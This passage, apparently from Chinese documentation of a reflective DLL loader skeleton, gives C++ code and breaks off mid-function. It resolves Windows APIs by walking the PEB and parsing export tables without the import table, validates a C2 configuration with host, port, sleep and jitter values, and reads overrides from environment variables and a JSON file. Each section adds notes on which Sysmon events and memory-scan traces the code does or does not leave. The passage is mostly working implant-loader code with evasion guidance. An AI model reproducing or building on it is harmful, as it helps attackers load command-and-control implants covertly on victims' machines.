本段通过 `gs:[0x60]` 取 PEB 并沿 `InMemoryOrderModuleList` 按模块名查找 `kernel32.dll` 或转发目标模块，再解析 `IMAGE_EXPORT_DIRECTORY` 的 `AddressOfNames`/`AddressOfNameOrdinals`/`AddressOfFunctions` 定位导出函数；遇到落在导出目录范围内的转发器字符串（形如 `KERNELBASE.VirtualAlloc`）时递归解析目标模块。该路径不调用任何导入函数，供源映像 IAT 尚未解析时执行。

```cpp
// udrl_skeleton.cpp 第 3/16 段：PEB 遍历与导出表/转发器解析
// 用途：不依赖源 IAT 取得 kernel32 及其转发目标模块的导出函数地址；输入为模块名与函数名。

// PEB_ENTRY_LIMIT：限制模块链表遍历次数，避免损坏链表导致死循环（正常进程远少于 128 个模块）。
constexpr DWORD kPebEntryLimit = 128;

// FindModuleBase：沿 PEB InMemoryOrderModuleList 查找 BaseDllName 匹配的已加载模块；找不到返回 NULL。
static HMODULE FindModuleBase(const CHAR* dllName) {
    PPEB peb = (PPEB)__readgsqword(0x60);                 // x64 进程 PEB 固定位于 gs:[0x60]
    if (!peb || !peb->Ldr) return NULL;                   // PEB 或 Ldr 不可用时失败
    LIST_ENTRY* head = &peb->Ldr->InMemoryOrderModuleList;
    LIST_ENTRY* cur = head->Flink;
    for (DWORD i = 0; cur && cur != head && i < kPebEntryLimit; ++i, cur = cur->Flink) {
        // InMemoryOrderModuleList 链接的是 LDR_DATA_TABLE_ENTRY::InMemoryOrderLinks 字段
        LDR_DATA_TABLE_ENTRY* entry = CONTAINING_RECORD(cur, LDR_DATA_TABLE_ENTRY, InMemoryOrderLinks);
        if (!entry->DllBase || !entry->BaseDllName.Buffer) continue;
        SIZE_T wchars = (SIZE_T)entry->BaseDllName.Length / sizeof(WCHAR);
        if (WcsEqAscii(entry->BaseDllName.Buffer, wchars, dllName)) {
            return (HMODULE)entry->DllBase;               // 命中目标模块
        }
    }
    return NULL;
}

// ResolveExportByName：在指定模块的导出表中按名称查找函数；支持一层递归解析转发器。
// 输入 mod 为模块基址，name 为导出名，depth 防止转发器递归失控；返回函数地址或 NULL。
static FARPROC ResolveExportByName(HMODULE mod, const CHAR* name, DWORD depth) {
    if (!mod || !name || depth > 2) return NULL;          // 参数非法或递归过深
    BYTE* base = (BYTE*)mod;
    IMAGE_DOS_HEADER* dos = (IMAGE_DOS_HEADER*)base;
    if (dos->e_magic != IMAGE_DOS_SIGNATURE) return NULL; // 模块不以 MZ 开头
    if (dos->e_lfanew < (LONG)sizeof(IMAGE_DOS_HEADER) || dos->e_lfanew > 0x100000) return NULL;
    IMAGE_NT_HEADERS64* nt = (IMAGE_NT_HEADERS64*)(base + dos->e_lfanew);
    if (nt->Signature != IMAGE_NT_SIGNATURE) return NULL; // 缺少 PE\0\0
    if (nt->OptionalHeader.Magic != IMAGE_NT_OPTIONAL_HDR64_MAGIC) return NULL; // 只处理 x64
    IMAGE_DATA_DIRECTORY dd = nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT];
    if (!dd.VirtualAddress || dd.Size < sizeof(IMAGE_EXPORT_DIRECTORY)) return NULL;
    IMAGE_EXPORT_DIRECTORY* exp = (IMAGE_EXPORT_DIRECTORY*)(base + dd.VirtualAddress);
    if (exp->NumberOfNames == 0 || exp->NumberOfNames > 65535 || exp->NumberOfFunctions == 0) return NULL;
    DWORD* names = (DWORD*)(base + exp->AddressOfNames);       // 导出名称 RVA 数组
    WORD* ords = (WORD*)(base + exp->AddressOfNameOrdinals);   // 名称索引到函数索引映射
    DWORD* funcs = (DWORD*)(base + exp->AddressOfFunctions);   // 函数 RVA 数组
    for (DWORD i = 0; i < exp->NumberOfNames; ++i) {
        const CHAR* fn = (const CHAR*)(base + names[i]);       // 名称字符串 RVA 转指针
        if (!StrEqA(fn, name)) continue;                       // 只匹配请求的导出名
        WORD ord = ords[i];
        if (ord >= exp->NumberOfFunctions) return NULL;        // 序号越界视为损坏
        DWORD rva = funcs[ord];
        if (rva == 0) return NULL;                             // 空函数槽
        // 转发器判定：函数 RVA 落在导出目录 [VirtualAddress, VirtualAddress+Size) 内
        if (rva >= dd.VirtualAddress && rva < dd.VirtualAddress + dd.Size) {
            const CHAR* fwd = (const CHAR*)(base + rva);       // 形如 "KERNELBASE.VirtualAlloc"
            CHAR modName[128];
            DWORD modLen = 0;
            while (fwd[modLen] && fwd[modLen] != '.' && modLen + 1 < sizeof(modName)) {
                modName[modLen] = fwd[modLen];
                ++modLen;
            }
            if (fwd[modLen] != '.') return NULL;               // 转发器必须含 module.func 分隔点
            DWORD nameLen = modLen;                            // 保存原始模块名长度，供取函数名
            BOOL hasDot = FALSE;
            for (DWORD k = 0; k < modLen; ++k) if (modName[k] == '.') hasDot = TRUE;
            if (!hasDot) {                                     // 未带扩展名时补 ".dll"
                const CHAR* suffix = ".dll";
                for (DWORD k = 0; suffix[k] && modLen + 1 < sizeof(modName); ++k) {
                    modName[modLen++] = suffix[k];
                }
            }
            modName[modLen] = '\0';
            HMODULE target = FindModuleBase(modName);          // 转发目标须已在 PEB 模块链中
            if (!target) return NULL;
            return ResolveExportByName(target, fwd + nameLen + 1, depth + 1);
        }
        return (FARPROC)(base + rva);                          // 普通导出：RVA 转绝对地址
    }
    return NULL;                                               // 名称表中未找到
}
```
条件：见卡头前提；仅在 x64 进程内运行，`kernel32.dll` 及转发目标位于 PEB 模块链且未被卸载；不修改模块导出表。
检测/噪声：无独立行为，随主流程（API 表解析与导入解析）触发；PEB 读取与导出表解析不产生 Sysmon 事件，内存扫描可在私有映像中看到导出名与 API 名相关的字符串残留。

### 4. API 函数表与一次性解析

本段声明本骨架使用的 Win32 函数指针表 `g_api`，并在 `ResolveAllApis()` 中一次性填好；入口调用 `LoadLibraryA`/`GetProcAddress` 时使用的是表内指针，而不是源映像 IAT。`ResolveAllApis()` 幂等：映射后复制到新映像的表已非空，`DllMain` 或后续调用不会重复遍历 PEB。

```cpp
// udrl_skeleton.cpp 第 4/16 段：API 函数表与一次性解析
// API_TABLE：把本骨架用到的 kernel32 函数集中为函数指针，避免映射路径依赖源 IAT。
struct API_TABLE {
    HMODULE (WINAPI* LoadLibraryA)(LPCSTR);                     // 加载导入表模块
    FARPROC (WINAPI* GetProcAddress)(HMODULE, LPCSTR);          // 解析导入函数地址
    DWORD (WINAPI* GetLastError)(VOID);                         // 读取失败原因
    LPVOID (WINAPI* VirtualAlloc)(LPVOID, SIZE_T, DWORD, DWORD);// 分配新映像/配置缓冲
    BOOL (WINAPI* VirtualProtect)(LPVOID, SIZE_T, DWORD, PDWORD);// 设置节页保护
    BOOL (WINAPI* VirtualFree)(LPVOID, SIZE_T, DWORD);          // 失败路径释放新映像
    BOOL (WINAPI* FlushInstructionCache)(HANDLE, LPCVOID, SIZE_T);// 刷新新代码页指令缓存
    HANDLE (WINAPI* GetCurrentProcess)(VOID);                   // FlushInstructionCache 的伪句柄
    HANDLE (WINAPI* CreateThread)(LPSECURITY_ATTRIBUTES, SIZE_T, LPTHREAD_START_ROUTINE,
                                  LPVOID, DWORD, LPDWORD);      // DllMain 启动 Dispatcher
    VOID (WINAPI* Sleep)(DWORD);                                // Dispatcher 分片休眠
    DWORD (WINAPI* GetEnvironmentVariableA)(LPCSTR, LPSTR, DWORD); // 四层配置的环境变量层
    HANDLE (WINAPI* CreateFileA)(LPCSTR, DWORD, DWORD, LPSECURITY_ATTRIBUTES,
                                 DWORD, DWORD, HANDLE);         // 读取 JSON 配置文件
    DWORD (WINAPI* GetFileSize)(HANDLE, LPDWORD);               // 配置文件大小
    BOOL (WINAPI* ReadFile)(HANDLE, LPVOID, DWORD, LPDWORD, LPOVERLAPPED); // 读取配置内容
    BOOL (WINAPI* CloseHandle)(HANDLE);                         // 关闭文件/线程句柄
    HANDLE (WINAPI* GetStdHandle)(DWORD);                       // stderr 句柄
    BOOL (WINAPI* WriteFile)(HANDLE, LPCVOID, DWORD, LPDWORD, LPOVERLAPPED); // 写 JSONL 日志
    VOID (WINAPI* OutputDebugStringA)(LPCSTR);                  // stderr 不可用时的日志回退
    VOID (WINAPI* GetSystemTime)(LPSYSTEMTIME);                 // 生成 UTC 时间戳
    ULONGLONG (WINAPI* GetTickCount64)(VOID);                   // 抖动取模与运行时间
};
// 全局 API 表：源映像解析后填入；映射新映像时复制到新映像的数据区。
API_TABLE g_api = {};

// LoadK32Api：把指定导出名解析为函数指针并写入 slot；失败返回 FALSE，不修改 slot 以外的状态。
template <typename T>
static BOOL LoadK32Api(T* slot, HMODULE k32, const CHAR* name) {
    FARPROC p = ResolveExportByName(k32, name, 0);              // 解析 kernel32 或其转发目标
    *slot = reinterpret_cast<T>(p);                             // FARPROC 转具体函数指针类型
    return p != NULL;
}

// 宏 LOAD_K32：任一函数缺失即记录 E_INTERNAL 并退出 ResolveAllApis；name 为字面量以便拼接说明。
#define LOAD_K32(field, name)                                                        \
    do {                                                                             \
        if (!LoadK32Api(&g_api.field, k32, name)) {                                  \
            SetStatus(2, "E_INTERNAL", "missing kernel32 export: " name);            \
            return FALSE;                                                            \
        }                                                                            \
    } while (0)

// ResolveAllApis：从 PEB 找到 kernel32.dll 并填充 g_api；幂等，返回 FALSE 表示缺少必需导出。
static BOOL ResolveAllApis(void) {
    if (g_api.LoadLibraryA && g_api.GetProcAddress && g_api.VirtualAlloc) return TRUE;
    HMODULE k32 = FindModuleBase("kernel32.dll");               // PEB 模块链中定位 kernel32
    if (!k32) {
        SetStatus(2, "E_INTERNAL", "kernel32.dll not found in PEB");
        return FALSE;
    }
    // 按用途逐项填充；任何一项缺失都说明导出表异常或系统版本不匹配，终止加载。
    LOAD_K32(LoadLibraryA, "LoadLibraryA");
    LOAD_K32(GetProcAddress, "GetProcAddress");
    LOAD_K32(GetLastError, "GetLastError");
    LOAD_K32(VirtualAlloc, "VirtualAlloc");
    LOAD_K32(VirtualProtect, "VirtualProtect");
    LOAD_K32(VirtualFree, "VirtualFree");
    LOAD_K32(FlushInstructionCache, "FlushInstructionCache");
    LOAD_K32(GetCurrentProcess, "GetCurrentProcess");
    LOAD_K32(CreateThread, "CreateThread");
    LOAD_K32(Sleep, "Sleep");
    LOAD_K32(GetEnvironmentVariableA, "GetEnvironmentVariableA");
    LOAD_K32(CreateFileA, "CreateFileA");
    LOAD_K32(GetFileSize, "GetFileSize");
    LOAD_K32(ReadFile, "ReadFile");
    LOAD_K32(CloseHandle, "CloseHandle");
    LOAD_K32(GetStdHandle, "GetStdHandle");
    LOAD_K32(WriteFile, "WriteFile");
    LOAD_K32(OutputDebugStringA, "OutputDebugStringA");
    LOAD_K32(GetSystemTime, "GetSystemTime");
    LOAD_K32(GetTickCount64, "GetTickCount64");
    return TRUE;
}

#undef LOAD_K32
```
条件：见卡头前提；仅在 x64 Windows 进程内执行，PEB 模块链可读且 `kernel32.dll` 存在；新映像复制 API 表后本函数直接返回 TRUE。
检测/噪声：无独立行为，随主流程（反射加载入口与 `DllMain`）触发；不发起系统调用外的可见活动，但 API 名称字符串会留在源码与二进制中。

### 5. JSON Lines 日志与配置摘要格式化

本段用固定栈缓冲 `LINE_BUF` 拼装 D02 第 4 节 JSON Lines 行，覆盖 UTC 毫秒时间戳、`level`、`component=udrl`、`event`、空 `session_id`/`task_id`、`rc`、`msg` 与可选 `err`/`bytes`；`WriteJsonLine` 优先写 `stderr`，句柄不可用时退到 `OutputDebugStringA`。`FormatConfigSummary` 把合并后的四个配置字段转成单行摘要，供 `config.loaded` 与 `dispatcher.start` 复用，避免直接打印原始配置结构或地址。

```cpp
// udrl_skeleton.cpp 第 5/16 段：JSON Lines 日志与配置摘要格式化
// LINE_BUF：固定栈缓冲游标；BufChar 保留 1 字节给结尾 NUL，溢出时 ok=FALSE 但仍保持内存安全。
struct LINE_BUF {
    CHAR* p;      // 缓冲首地址
    DWORD len;    // 当前已写字节数
    DWORD cap;    // 缓冲容量
    BOOL ok;      // FALSE 表示曾尝试写入超出容量
};

// BufInit：初始化缓冲并把首字节置 NUL；不依赖 CRT。
static void BufInit(LINE_BUF* b, CHAR* p, DWORD cap) {
    b->p = p; b->len = 0; b->cap = cap; b->ok = TRUE;
    if (cap > 0) p[0] = '\0';
}

// BufChar：追加一个字节；保留结尾 NUL 位置，溢出只标记不越界。
static void BufChar(LINE_BUF* b, CHAR c) {
    if (b->len + 1 < b->cap) {
        b->p[b->len++] = c;
        b->p[b->len] = '\0';
    } else {
        b->ok = FALSE;
    }
}

// BufStr：追加 NUL 结尾字符串；空指针忽略。
static void BufStr(LINE_BUF* b, const CHAR* s) {
    if (!s) return;
    while (*s) BufChar(b, *s++);
}

// BufU32：无符号十进制追加；0 单独输出一个 '0'。
static void BufU32(LINE_BUF* b, DWORD v) {
    CHAR tmp[10];
    DWORD n = 0;
    if (v == 0) { BufChar(b, '0'); return; }
    while (v > 0) { tmp[n++] = (CHAR)('0' + (v % 10)); v /= 10; }
    while (n > 0) BufChar(b, tmp[--n]);
}

// Buf2：固定两位十进制（00–99），用于月、日、时、分、秒与年份前两位。
static void Buf2(LINE_BUF* b, DWORD v) {
    BufChar(b, (CHAR)('0' + ((v / 10) % 10)));
    BufChar(b, (CHAR)('0' + (v % 10)));
}

// Buf3：固定三位十进制（000–999），用于毫秒。
static void Buf3(LINE_BUF* b, DWORD v) {
    BufChar(b, (CHAR)('0' + ((v / 100) % 10)));
    Buf2(b, v % 100);
}

// Buf4：固定四位十进制，用于年份。
static void Buf4(LINE_BUF* b, DWORD v) {
    Buf2(b, (v / 100) % 100);
    Buf2(b, v % 100);
}

// BufJsonEscaped：按 RFC 8259 转义字符串；引号/反斜杠/常见控制字符转义，其余 C0 用 \u00XX。
static void BufJsonEscaped(LINE_BUF* b, const CHAR* s) {
    if (!s) return;
    const CHAR* hex = "0123456789abcdef";
    for (const BYTE* p = (const BYTE*)s; *p; ++p) {
        BYTE c = *p;
        if (c == '"') { BufStr(b, "\\\""); continue; }
        if (c == '\\') { BufStr(b, "\\\\"); continue; }
        if (c == '\n') { BufStr(b, "\\n"); continue; }
        if (c == '\r') { BufStr(b, "\\r"); continue; }
        if (c == '\t') { BufStr(b, "\\t"); continue; }
        if (c < 0x20) {                         // 其余控制字符用 6 位 Unicode 转义
            BufStr(b, "\\u00");
            BufChar(b, hex[(c >> 4) & 0x0F]);
            BufChar(b, hex[c & 0x0F]);
            continue;
        }
        BufChar(b, (CHAR)c);                    // 普通可打印 ASCII/UTF-8 字节原样保留
    }
}

// WriteJsonLine：输出一行 D02 JSON Lines；rc 决定 level，err 非空时附加 err，withBytes 为 TRUE 时附加 bytes。
// 输入 msg/event 为常量或自用短句；输出到 stderr，失败时回退 OutputDebugStringA；不抛出异常。
static void WriteJsonLine(DWORD rc, const CHAR* event, const CHAR* msg, const CHAR* err,
                          DWORD bytes, BOOL withBytes) {
    if (!g_api.GetStdHandle && !g_api.OutputDebugStringA) return;  // API 尚未就绪时静默
    CHAR line[1024];
    LINE_BUF b;
    BufInit(&b, line, (DWORD)sizeof(line));
    SYSTEMTIME st;
    if (g_api.GetSystemTime) g_api.GetSystemTime(&st); else ZeroBytes(&st, sizeof(st));
    BufStr(&b, "{\"ts\":\"");
    Buf4(&b, st.wYear); BufChar(&b, '-'); Buf2(&b, st.wMonth); BufChar(&b, '-'); Buf2(&b, st.wDay);
    BufChar(&b, 'T'); Buf2(&b, st.wHour); BufChar(&b, ':'); Buf2(&b, st.wMinute);
    BufChar(&b, ':'); Buf2(&b, st.wSecond); BufChar(&b, '.'); Buf3(&b, st.wMilliseconds);
    BufStr(&b, "Z\",\"level\":\"");
    BufStr(&b, rc == 0 ? "INFO" : (rc >= 4 ? "ERROR" : "WARN"));  // 结果码映射到 D02 级别
    BufStr(&b, "\",\"component\":\"udrl\",\"event\":\"");
    BufJsonEscaped(&b, event);
    BufStr(&b, "\",\"session_id\":\"\",\"task_id\":\"\",\"rc\":");
    BufU32(&b, rc);
    BufStr(&b, ",\"msg\":\"");
    BufJsonEscaped(&b, msg);
    BufChar(&b, '"');
    if (err && err[0] != '\0') {                // 可选 err：仅非空时输出
        BufStr(&b, ",\"err\":\"");
        BufJsonEscaped(&b, err);
        BufChar(&b, '"');
    }
    if (withBytes) {                            // 可选 bytes：载荷/映像字节数
        BufStr(&b, ",\"bytes\":");
        BufU32(&b, bytes);
    }
    BufStr(&b, "}\n");
    if (!b.ok) return;                          // 超长消息丢弃整行，避免输出破损 JSON
    HANDLE h = NULL;
    if (g_api.GetStdHandle) h = g_api.GetStdHandle(STD_ERROR_HANDLE);
    DWORD written = 0;
    BOOL wrote = FALSE;
    if (h && h != INVALID_HANDLE_VALUE && g_api.WriteFile) {
        wrote = g_api.WriteFile(h, line, b.len, &written, NULL);
    }
    if (!wrote && g_api.OutputDebugStringA) g_api.OutputDebugStringA(line);  // 调试器回退通道
}

// FormatConfigSummary：把合并后的四个配置字段写入调用方缓冲，输出单行便于日志复用。
static void FormatConfigSummary(CHAR* out, DWORD cap, const UDRL_CONFIG* cfg) {
    LINE_BUF b;
    BufInit(&b, out, cap);
    BufStr(&b, "host="); BufStr(&b, cfg->host);
    BufStr(&b, " port="); BufU32(&b, cfg->port);
    BufStr(&b, " sleep_ms="); BufU32(&b, cfg->sleep_ms);
    BufStr(&b, " jitter="); BufU32(&b, cfg->jitter);
}
```
条件：见卡头前提；本段另需 `ResolveAllApis()` 已成功（至少 `GetSystemTime`/`GetStdHandle`/`WriteFile` 或 `OutputDebugStringA` 可用）；日志只写 `stderr` 或调试输出，不落盘。
检测/噪声：写 `stderr` 不产生系统遥测；若调用方把 `stderr` 重定向到文件，会产生文件创建/写入事件（属调用方日志噪声）；日志不含令牌、真实域名与绝对地址。

### 6. 配置结构校验

本段按 D02 与清单行约束校验合并后的 `UDRL_CONFIG`：`magic` 必须匹配、`sleep_ms` 在 100–86400000、`jitter` 在 0–90、`host` 为 1–63 字符且仅含主机合法字符、`port` 非 0、`uri` 以 `/` 开头且不含非法字符与连续 `//`。失败时 `SetStatus` 写入对应结果码：结构魔数不符为 `E_VERIFY`（3），数值或格式非法为 `E_ARG`（1）。

```cpp
// udrl_skeleton.cpp 第 6/16 段：配置结构校验
// IsValidHost：校验 host[64] 必须 NUL 终止、长度 1–63、仅 [A-Za-z0-9.-]，首尾不能是 '.' 或 '-'。
static BOOL IsValidHost(const CHAR* s) {
    if (!s) return FALSE;
    SIZE_T n = BoundedLen(s, kHostBuf);                 // 在 64 字节内寻找 NUL
    if (n == 0 || n >= kHostBuf) return FALSE;          // 空串或未终止
    CHAR first = s[0];
    CHAR last = s[n - 1];
    if (first == '.' || first == '-' || last == '.' || last == '-') return FALSE;
    for (SIZE_T i = 0; i < n; ++i) {                    // 逐字符限定为主机名字符集
        CHAR c = s[i];
        BOOL ok = (c >= 'a' && c <= 'z') || (c >= 'A' && c <= 'Z') ||
                  (c >= '0' && c <= '9') || c == '.' || c == '-';
        if (!ok) return FALSE;                          // 拒绝协议前缀、端口、路径与空白
    }
    return TRUE;
}

// IsValidUri：校验 uri[64] 以 '/' 开头、长度 1–63、仅允许 D02 规定字符且无连续 "//"。
static BOOL IsValidUri(const CHAR* s) {
    if (!s) return FALSE;
    SIZE_T n = BoundedLen(s, kUriBuf);
    if (n == 0 || n >= kUriBuf || s[0] != '/') return FALSE;
    for (SIZE_T i = 0; i < n; ++i) {
        CHAR c = s[i];
        BOOL ok = (c >= 'a' && c <= 'z') || (c >= 'A' && c <= 'Z') ||
                  (c >= '0' && c <= '9') || c == '.' || c == '_' ||
                  c == '~' || c == '/' || c == '-';
        if (!ok) return FALSE;                          // 拒绝 ? # 空格与非允许字符
        if (c == '/' && i > 0 && s[i - 1] == '/') return FALSE;  // 拒绝连续 //
    }
    return TRUE;
}

// ValidateConfig：对完整配置做最终校验，失败时写入 D02 结果码与短码，成功返回 TRUE。
static BOOL ValidateConfig(const UDRL_CONFIG* cfg) {
    if (!cfg) { SetStatus(3, "E_VERIFY", "null config pointer"); return FALSE; }
    if (cfg->magic != kUdrlMagic) { SetStatus(3, "E_VERIFY", "config magic mismatch"); return FALSE; }
    if (cfg->sleep_ms < kSleepMinMs || cfg->sleep_ms > kSleepMaxMs) {
        SetStatus(1, "E_ARG", "sleep_ms out of range 100-86400000");
        return FALSE;
    }
    if (cfg->jitter > kMaxJitter) {
        SetStatus(1, "E_ARG", "jitter out of range 0-90");
        return FALSE;
    }
    if (!IsValidHost(cfg->host)) {
        SetStatus(1, "E_ARG", "c2_host invalid or longer than 63 chars");
        return FALSE;
    }
    if (cfg->port == 0) {
        SetStatus(1, "E_ARG", "c2_port must be 1-65535");
        return FALSE;
    }
    if (!IsValidUri(cfg->uri)) {
        SetStatus(1, "E_ARG", "uri must start with / and use allowed chars");
        return FALSE;
    }
    return TRUE;                                        // 所有字段合法
}
```
条件：见卡头前提；本段只做内存与字符串判定，不访问系统资源；输入须为完整 `UDRL_CONFIG`（含 `uri`）。
检测/噪声：无独立行为，随配置合并与反射加载入口触发；失败时由调用方写 `loader.fail`/`dll.fail` 日志，本段不产生系统事件。

### 7. 环境变量覆盖与配置文件读取

本段实现配置合并的中间两层所需 I/O：`ApplyEnvOverrides` 读取 `CSKF_C2_HOST`、`CSKF_C2_PORT`、`CSKF_SLEEP_MS`、`CSKF_JITTER` 并按类型解析，数字解析失败返回 `E_VERIFY`，长度/端口越界返回 `E_ARG`；`ReadConfigFile` 用 `CreateFileA`/`GetFileSize`/`ReadFile`/`CloseHandle` 读入 ≤1 MiB 配置，区分“不存在”（`*outNotFound=TRUE`，由调用方决定显式路径报错还是默认路径跳过）与访问拒绝（`E_PERM`）、空文件/超限/读取失败（`E_JSON`）。

```cpp
// udrl_skeleton.cpp 第 7/16 段：环境变量覆盖与配置文件读取
// ParseDecimalU32：严格解析无符号十进制（仅数字、无正负号与空白、不溢出 32 位）；失败返回 FALSE。
static BOOL ParseDecimalU32(const CHAR* s, DWORD* out) {
    if (!s || !*s || !out) return FALSE;
    ULONGLONG v = 0;
    for (const CHAR* p = s; *p; ++p) {
        if (*p < '0' || *p > '9') return FALSE;          // 拒绝符号、空白与小数的语法
        v = v * 10 + (DWORD)(*p - '0');
        if (v > 0xFFFFFFFFull) return FALSE;            // 超出 uint32 范围
    }
    *out = (DWORD)v;
    return TRUE;
}

// ApplyEnvOverrides：按 D02 环境变量层覆盖配置；未设置或空值视为未提供。
// 返回 FALSE 时已写入 g_state 结果码；数字解析失败为 E_VERIFY，字段长度/端口非法为 E_ARG。
static BOOL ApplyEnvOverrides(UDRL_CONFIG* cfg) {
    CHAR buf[320];
    DWORD n = g_api.GetEnvironmentVariableA("CSKF_C2_HOST", buf, (DWORD)sizeof(buf));
    if (n >= sizeof(buf)) { SetStatus(1, "E_ARG", "CSKF_C2_HOST too long"); return FALSE; }
    if (n > 0) {                                         // 环境变量非空才覆盖
        if (!StrCpyBounded(cfg->host, kHostBuf, buf)) {
            SetStatus(1, "E_ARG", "CSKF_C2_HOST exceeds 63 chars");
            return FALSE;
        }
    }
    n = g_api.GetEnvironmentVariableA("CSKF_C2_PORT", buf, (DWORD)sizeof(buf));
    if (n >= sizeof(buf)) { SetStatus(1, "E_ARG", "CSKF_C2_PORT too long"); return FALSE; }
    if (n > 0) {
        DWORD v = 0;
        if (!ParseDecimalU32(buf, &v)) { SetStatus(3, "E_VERIFY", "CSKF_C2_PORT not uint32"); return FALSE; }
        if (v == 0 || v > 65535) { SetStatus(1, "E_ARG", "CSKF_C2_PORT out of range"); return FALSE; }
        cfg->port = (WORD)v;
    }
    n = g_api.GetEnvironmentVariableA("CSKF_SLEEP_MS", buf, (DWORD)sizeof(buf));
    if (n >= sizeof(buf)) { SetStatus(1, "E_ARG", "CSKF_SLEEP_MS too long"); return FALSE; }
    if (n > 0) {
        DWORD v = 0;
        if (!ParseDecimalU32(buf, &v)) { SetStatus(3, "E_VERIFY", "CSKF_SLEEP_MS not uint32"); return FALSE; }
        cfg->sleep_ms = v;                               // 范围由 ValidateConfig 统一判定
    }
    n = g_api.GetEnvironmentVariableA("CSKF_JITTER", buf, (DWORD)sizeof(buf));
    if (n >= sizeof(buf)) { SetStatus(1, "E_ARG", "CSKF_JITTER too long"); return FALSE; }
    if (n > 0) {
        DWORD v = 0;
        if (!ParseDecimalU32(buf, &v)) { SetStatus(3, "E_VERIFY", "CSKF_JITTER not uint32"); return FALSE; }
        cfg->jitter = v;                                 // 范围由 ValidateConfig 统一判定
    }
    return TRUE;
}

// ReadConfigFile：读取配置文件到调用方缓冲；返回 TRUE 时 *outLen 为实际字节数。
// 文件不存在时置 *outNotFound=TRUE 并返回 FALSE（不写 g_state），由调用方区分显式/默认路径；
// 权限拒绝写 E_PERM（4）；空文件、超 1 MiB、读取失败写 E_JSON（3）；打开其他错误写 E_ARG（1）。
static BOOL ReadConfigFile(const CHAR* path, CHAR* buf, DWORD cap, DWORD* outLen, BOOL* outNotFound) {
    *outNotFound = FALSE;
    if (!path || !buf || !outLen) { SetStatus(1, "E_ARG", "invalid config path argument"); return FALSE; }
    HANDLE h = g_api.CreateFileA(path, GENERIC_READ, FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE,
                                 NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
    if (h == INVALID_HANDLE_VALUE) {
        DWORD e = g_api.GetLastError();
        if (e == ERROR_FILE_NOT_FOUND || e == ERROR_PATH_NOT_FOUND) {
            *outNotFound = TRUE;                         // 缺失单独返回，不覆盖状态
            return FALSE;
        }
        if (e == ERROR_ACCESS_DENIED) { SetStatus(4, "E_PERM", "config file access denied"); return FALSE; }
        SetStatus(1, "E_ARG", "config file open failed");
        return FALSE;
    }
    DWORD size = g_api.GetFileSize(h, NULL);
    if (size == INVALID_FILE_SIZE) {                     // 0xFFFFFFFF：需查 GetLastError
        DWORD e = g_api.GetLastError();
        g_api.CloseHandle(h);
        if (e == ERROR_ACCESS_DENIED) SetStatus(4, "E_PERM", "config file size denied");
        else SetStatus(1, "E_ARG", "config file size failed");
        return FALSE;
    }
    if (size == 0) {
        g_api.CloseHandle(h);
        SetStatus(3, "E_JSON", "config file empty");
        return FALSE;
    }
    if (size > cap) {
        g_api.CloseHandle(h);
        SetStatus(3, "E_JSON", "config file exceeds 1 MiB");
        return FALSE;
    }
    DWORD total = 0;
    while (total < size) {                               // 循环读满，处理部分读取
        DWORD got = 0;
        if (!g_api.ReadFile(h, buf + total, size - total, &got, NULL) || got == 0) {
            DWORD e = g_api.GetLastError();
            g_api.CloseHandle(h);
            if (e == ERROR_ACCESS_DENIED) SetStatus(4, "E_PERM", "config file read denied");
            else SetStatus(3, "E_JSON", "config file read failed");
            return FALSE;
        }
        total += got;
    }
    g_api.CloseHandle(h);                                // 关闭文件句柄，避免句柄泄漏
    *outLen = total;
    return TRUE;
}
```
条件：见卡头前提；本段另需 `ResolveAllApis()` 已提供环境变量与文件 API；读取路径只来自 `CSKF_*` 环境变量或调用方传入；不创建或修改文件。
检测/噪声：环境变量读取不产生 Sysmon 事件；若 `CSKF_CONFIG` 或默认 `./cskf.json` 存在，`CreateFileA` 读取会留下文件访问审计（若开启）与句柄活动，配置文件本身不由本文件生成。

### 8. UTF-8 校验与最小 JSON 游标/字符串/数值解析

本段提供扁平配置 JSON 解析所需的基础：`IsValidUtf8` 按 RFC 3629 的字节序列规则拒绝 BOM 外非法编码与过长编码，`JSON_CURSOR` 记录扫描位置，`JsonParseString` 解码字符串与 `\uXXXX`（代理项拒绝，非 ASCII 码点按 UTF-8 写入），`JsonParseU32` 只接受无符号十进制整数，另有 `JsonSkipString`/`JsonSkipValue` 跳过未知字段的基础类型值。所有越界都通过 `p < end` 检查，不依赖 NUL 终止。

```cpp
// udrl_skeleton.cpp 第 8/16 段：UTF-8 校验与最小 JSON 游标/字符串/数值解析
// IsValidUtf8：校验字节串为合法 UTF-8；拒绝过长编码、代理项与超出 U+10FFFF 的序列。
static BOOL IsValidUtf8(const BYTE* d, DWORD len) {
    DWORD i = 0;
    while (i < len) {
        BYTE c = d[i];
        if (c < 0x80) { ++i; continue; }                 // ASCII 单字节
        if (c >= 0xC2 && c <= 0xDF) {                    // 2 字节序列
            if (i + 1 >= len || (d[i + 1] & 0xC0) != 0x80) return FALSE;
            i += 2; continue;
        }
        if (c == 0xE0) {                                 // 3 字节，排除过长编码
            if (i + 2 >= len || d[i + 1] < 0xA0 || d[i + 1] > 0xBF ||
                (d[i + 2] & 0xC0) != 0x80) return FALSE;
            i += 3; continue;
        }
        if ((c >= 0xE1 && c <= 0xEC) || c == 0xEE || c == 0xEF) {
            if (i + 2 >= len || (d[i + 1] & 0xC0) != 0x80 || (d[i + 2] & 0xC0) != 0x80) return FALSE;
            i += 3; continue;
        }
        if (c == 0xED) {                                 // 拒绝 UTF-16 代理项
            if (i + 2 >= len || d[i + 1] < 0x80 || d[i + 1] > 0x9F ||
                (d[i + 2] & 0xC0) != 0x80) return FALSE;
            i += 3; continue;
        }
        if (c == 0xF0) {                                 // 4 字节，排除过长编码
            if (i + 3 >= len || d[i + 1] < 0x90 || d[i + 1] > 0xBF ||
                (d[i + 2] & 0xC0) != 0x80 || (d[i + 3] & 0xC0) != 0x80) return FALSE;
            i += 4; continue;
        }
        if (c >= 0xF1 && c <= 0xF3) {
            if (i + 3 >= len || (d[i + 1] & 0xC0) != 0x80 || (d[i + 2] & 0xC0) != 0x80 ||
                (d[i + 3] & 0xC0) != 0x80) return FALSE;
            i += 4; continue;
        }
        if (c == 0xF4) {                                 // 上限 U+10FFFF
            if (i + 3 >= len || d[i + 1] < 0x80 || d[i + 1] > 0x8F ||
                (d[i + 2] & 0xC0) != 0x80 || (d[i + 3] & 0xC0) != 0x80) return FALSE;
            i += 4; continue;
        }
        return FALSE;                                    // 其余首字节非法
    }
